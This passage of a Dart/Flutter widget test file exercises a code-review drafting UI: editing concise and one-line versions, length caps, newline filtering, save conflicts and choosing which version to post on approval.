          expect(robot.exists('fleet.detail.no_one_line'), isTrue);
          await robot.settle();

        case 'positive_edit_condensed_saves':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('Concise');
          await robot.selectMode('Edit');
          await robot.editCondensed('- rewritten\n');
          await robot.save();
          final req = robot.log.last(updateRpc)!.request as UpdateReviewRequest;
          expect(req.body, 'orig');
          expect(req.condensedBody, '- rewritten\n');
          expect(req.hasOneLine(), isFalse, reason: 'an untouched one line stays absent');
          expect(req.expectedBodySha256, 'sha-of-orig');
          await robot.settle();

        case 'corner_empty_condensed_body_clears':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('Concise');
          await robot.selectMode('Edit');
          await robot.editCondensed('');
          await robot.save();
          final req = robot.log.last(updateRpc)!.request as UpdateReviewRequest;
          // Decoded off the wire: an explicit "" is present (clear), not absent.
          expect(req.hasCondensedBody(), isTrue);
          expect(req.condensedBody, '');
          await robot.settle();

        case 'positive_edit_one_line_saves':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('One line');
          await robot.selectMode('Edit');
          await robot.editOneLine('Needs a test for the cap.');
          await robot.save();
          final req = robot.log.last(updateRpc)!.request as UpdateReviewRequest;
          expect(req.oneLine, 'Needs a test for the cap.');
          expect(req.hasCondensedBody(), isFalse);
          await robot.settle();

        case 'adversarial_one_line_newline_filtered':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('One line');
          await robot.selectMode('Edit');
          await robot.editOneLine('ok\n## Approve\r\nnow');
          await robot.save();
          final req = robot.log.last(updateRpc)!.request as UpdateReviewRequest;
          expect(req.oneLine.contains('\n') || req.oneLine.contains('\r'), isFalse,
              reason: req.oneLine);
          await robot.settle();

        case 'boundary_one_line_capped_at_280':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('One line');
          await robot.selectMode('Edit');
          await robot.editOneLine('x' * 300);
          await robot.save();
          final req = robot.log.last(updateRpc)!.request as UpdateReviewRequest;
          expect(req.oneLine.length, 280);
          await robot.settle();

        case 'corner_absent_condensed_body_unchanged':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectMode('Edit');
          await robot.editBody('new body');
          await robot.save();
          final req = robot.log.last(updateRpc)!.request as UpdateReviewRequest;
          expect(req.body, 'new body');
          expect(req.hasCondensedBody(), isFalse);
          expect(req.hasOneLine(), isFalse);
          expect(req.expectedBodySha256, 'sha-of-orig');
          await robot.settle();

        case 'negative_save_conflict_reloads':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'conflict';
          await robot.load();
          await robot.selectReview('r1');
          final gets = robot.log.countOf(getRpc);
          await robot.selectMode('Edit');
          await robot.editBody('mine');
          await robot.save();
          await robot.pumpUntil(() => robot.textShown('Someone else changed this draft'),
              reason: 'conflict snack');
          await robot.pumpUntil(() => robot.log.countOf(getRpc) > gets,
              reason: 'the draft reloads');
          await robot.settle();

        case 'positive_stale_notice_shown':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig', stale: true);
          await robot.load();
          await robot.selectReview('r1');
          expect(robot.exists('fleet.detail.stale'), isFalse, reason: 'not on Full');
          await robot.selectVersion('Concise');
          expect(robot.exists('fleet.detail.stale'), isTrue);
          await robot.settle();

        case 'negative_short_edit_blocks_post':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('orig');
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('One line');
          await robot.selectMode('Edit');
          await robot.editOneLine('changed');
          final btn = tester.widget(robot.byKey('fleet.detail.approve')) as dynamic;
          expect(btn.onPressed, isNull);
          await robot.settle();

        case 'positive_row_default_posted':
          fake.listReviewsResponse = reviews([summary(id: 'r1')
            ..hasCondensed = true
            ..oneLine = 'LGTM.']);
          fake.sessionListResponse =
              roster([FleetSession(id: 's1', repo: 'owner__name', post: 'condensed')]);
          fake.getReviewResponse = withShort('# Body');
          fake.approveResponse = ApproveReply()..status = 'posted';
          await robot.load();
          await robot.selectReview('r1');
          await robot.openApprove();
          await robot.confirmApprove();
          final req = robot.log.last(approveRpc)!.request as ApproveRequest;
          expect(req.post, 'condensed');
          await robot.settle();

        case 'positive_pick_one_line_posted':
          fake.listReviewsResponse = reviews([summary(id: 'r1')
            ..hasCondensed = true
            ..oneLine = 'LGTM.']);
          fake.getReviewResponse = withShort('# Body');
          fake.approveResponse = ApproveReply()..status = 'posted';
          await robot.load();
          await robot.selectReview('r1');
          await robot.openApprove();
          await robot.pickPost('one_line');
          await robot.confirmApprove();
          final req = robot.log.last(approveRpc)!.request as ApproveRequest;
          expect(req.post, 'one_line');
          await robot.settle();

        case 'positive_saved_one_line_postable':
          // The list (history) still has no one line; the saved edit lives in the
          // detail's read until the draft is posted.
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('# Body', condensed: '', oneLine: '');
          fake.updateReviewResponse = UpdateReviewReply()..status = 'updated';
          fake.approveResponse = ApproveReply()..status = 'posted';
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('One line');
          await robot.selectMode('Edit');
          await robot.editOneLine('Written just now.');
          fake.getReviewResponse =
              withShort('# Body', condensed: '', oneLine: 'Written just now.');
          final gets = robot.log.countOf(getRpc);
          await robot.save();
          await robot.pumpUntil(() => robot.log.countOf(getRpc) > gets,
              reason: 'the detail re-reads after the save');
          await robot.settle();
          expect(robot.exists('fleet.review.one_line.r1'), isTrue);
          await robot.openApprove();
          expect(robot.postChoiceEnabled('one_line'), isTrue);
          await robot.pickPost('one_line');
          await robot.confirmApprove();
          final req = robot.log.last(approveRpc)!.request as ApproveRequest;
          expect(req.post, 'one_line');
          await robot.settle();

        case 'positive_approve_shows_what_is_posted':
          fake.listReviewsResponse = reviews([summary(id: 'r1')
            ..hasCondensed = true
            ..oneLine = 'LGTM: one nit.']);
          fake.getReviewResponse = withShort('# Body');
          await robot.load();
          await robot.selectReview('r1');
          await robot.openApprove();
          await robot.pickPost('one_line');
          expect(robot.exists('fleet.approve.preview'), isTrue);
          expect(robot.textShown('LGTM: one nit.'), isTrue);
          await robot.pickPost('condensed');
          expect(robot.textShown('first point'), isTrue);
          await robot.cancelApprove();
          await robot.settle();

        case 'adversarial_approve_rereads_stale_list':
          // The list (and the detail's first read) know of no one line; another
          // operator saves one before this one opens Approve.
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('# Body', condensed: '', oneLine: '');
          await robot.load();
          await robot.selectReview('r1');
          fake.getReviewResponse =
              withShort('# Body', condensed: '', oneLine: 'Saved by someone else.');
          final gets = robot.log.countOf(getRpc);
          await robot.openApprove();
          await robot.pumpUntil(() => robot.exists('fleet.approve.preview'),
              reason: 'the dialog opens after the re-read');
          expect(robot.log.countOf(getRpc), greaterThan(gets));
          expect(robot.postChoiceEnabled('one_line'), isTrue);
          await robot.pickPost('one_line');
          expect(robot.textShown('Saved by someone else.'), isTrue);
          await robot.cancelApprove();
          await robot.settle();

        case 'boundary_truncated_blocks_save_on_short_tab':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.getReviewResponse = withShort('# Body')..truncated = true;
          await robot.load();
          await robot.selectReview('r1');
          await robot.selectVersion('Concise');
          await robot.selectMode('Edit');
          await robot.editCondensed('- changed\n');
          final save = tester.widget(robot.byKey('fleet.detail.save')) as dynamic;
          expect(save.onPressed, isNull);
          await robot.settle();

        case 'negative_missing_versions_disabled':
          // The row wants the concise version, but this draft has none.
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.sessionListResponse =
              roster([FleetSession(id: 's1', repo: 'owner__name', post: 'condensed')]);
          fake.getReviewResponse = body('# Body');
          fake.approveResponse = ApproveReply()..status = 'posted';
          await robot.load();
          await robot.selectReview('r1');
          await robot.openApprove();
          for (final w in ['condensed', 'one_line', 'both']) {
            expect(robot.postChoiceEnabled(w), isFalse, reason: w);
          }
          expect(robot.postChoiceEnabled('full'), isTrue);
          await robot.confirmApprove();
          final req = robot.log.last(approveRpc)!.request as ApproveRequest;
          expect(req.post, 'full');
          await robot.settle();

        case 'positive_roster_post_choice_round_trips':
          await loadRoster([
            FleetSession(
                id: 's1',
                user: 'acme',
                repo: 'acme__w',
                forgeId: 'github-42',
                post: 'both',
                maxPrs: 10,
                prAuthors: ['randomizedcoder']),
          ]);
          await robot.openSessionDialog('fleet.session.edit.s1');
          await robot.pickSessionPost('One line');
          await robot.saveSession();
          expect(lastPut().post, 'one_line');
          // Fields the dialog doesn't show ride over from the row.
          expect(lastPut().maxPrs, 10);
          expect(lastPut().prAuthors, ['randomizedcoder']);
          await robot.settle();

        default:
          fail('no test body for row ${row.label}');
      }
    });
  }
}
